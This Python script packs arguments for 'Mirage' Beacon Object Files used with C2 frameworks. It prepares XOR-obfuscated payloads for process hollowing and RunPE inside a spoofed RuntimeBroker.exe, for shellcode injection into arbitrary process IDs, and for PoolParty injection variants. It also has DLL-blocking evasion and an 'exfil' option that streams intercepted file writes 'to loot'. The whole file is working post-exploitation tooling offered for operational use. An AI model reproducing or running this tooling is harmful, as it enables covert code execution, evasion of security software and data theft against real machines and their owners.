#!/usr/bin/env python3
"""Standalone argument packer for Mirage BOFs (use with any C2 / BOF runner).

Writes the raw packed argument buffer to -o (or stdout hex length summary).
Feed that file's bytes directly as BOF arguments to entry point `go` (x64).

Examples:
  # RunPE BOF (dist/runpe.x64.o)
  python3 pack_args.py runpe --exe /path/tool.exe --tech cascade -o args.bin
  # Shellcode BOF (dist/inject.x64.o)
  python3 pack_args.py shellcode --mode spawn --bin payload.bin --tech p3 --block-dll -o args.bin
  python3 pack_args.py shellcode --mode inject --pid 1234 --bin payload.bin --tech wth -o args.bin
  # PoolParty BOF variant 3 (dist/pool_v3.x64.o)
  python3 pack_args.py shellcode --mode spawn --bin payload.bin --tech pool --variant 3 -o args.bin
"""
import argparse
import os
import struct
import sys


def _field_bytes(s):
    b = s.encode("utf-8") if isinstance(s, str) else s
    return struct.pack("<I", len(b)) + b


def _pstr(s):
    b = (s if isinstance(s, bytes) else s.encode("utf-8")) + b"\x00"
    return struct.pack("<I", len(b)) + b


def _pack(fields, wrap_count=True):
    body = b"".join(fields)
    return (struct.pack("<I", len(fields)) + body) if wrap_count else body


def _xor_rec(raw):
    key = os.urandom(16)
    enc = bytes(b ^ key[i & 15] for i, b in enumerate(raw))
    return key + enc


def main():
    ap = argparse.ArgumentParser(description="Pack Mirage BOF arguments")
    sub = ap.add_subparsers(dest="kind", required=True)

    r = sub.add_parser("runpe")
    r.add_argument("--exe", required=True)
    r.add_argument("--skel", default=r"C:\Windows\System32\RuntimeBroker.exe")
    r.add_argument("--tech", default="cascade", choices=["cascade", "apc", "thread", "hollow"])
    r.add_argument("--timeout", type=int, default=20)
    r.add_argument("--map", default="section", choices=["section", "va"])
    r.add_argument("--block-dll", action="store_true")
    r.add_argument("--exfil", action="store_true", help="Intercept CreateFileA/W writes and stream to loot")
    r.add_argument("--args", default="", help="Command line args string passed to target process")
    r.add_argument("-o", "--out", default="")

    s = sub.add_parser("shellcode")
    s.add_argument("--mode", required=True, choices=["spawn", "inject"])
    s.add_argument("--bin", required=True)
    s.add_argument("--tech", default="thread")
    s.add_argument("--skel", default="")
    s.add_argument("--pid", type=int, default=0)
    s.add_argument("--variant", type=int, default=7)
    s.add_argument("--block-dll", action="store_true")
    s.add_argument("-o", "--out", default="")

    args = ap.parse_args()

    if args.kind == "runpe":
        raw = open(os.path.expanduser(args.exe), "rb").read()
        payload = _pack([
            _pstr(args.skel),
            _pstr(args.args),
            _pstr(args.tech),
            _field_bytes(struct.pack("<I", int(args.timeout) * 1000)),
            _field_bytes(_xor_rec(raw)),
            _pstr(args.map),
            _pstr(",".join(f for f, on in (("blockdll", args.block_dll), ("exfil", args.exfil)) if on).encode("latin1")),
        ])
        obj = "runpe.x64.o"
    else:
        raw = open(os.path.expanduser(args.bin), "rb").read()
        payload = _pack([
            _pstr(args.mode),
            _pstr(args.tech),
            _pstr(args.skel),
            _field_bytes(struct.pack("<I", int(args.pid))),
            _field_bytes(_xor_rec(raw)),
            _pstr(b"blockdll" if args.block_dll else b""),
        ])
        obj = ("pool_v%d.x64.o" % args.variant) if args.tech in ("pool", "poolparty") else "inject.x64.o"

    if args.out:
        open(args.out, "wb").write(payload)
        sys.stderr.write("wrote %d bytes packed args to %s — run %s entrypoint 'go'\n" % (len(payload), args.out, obj))
    else:
        sys.stdout.buffer.write(payload)


if __name__ == "__main__":
    main()
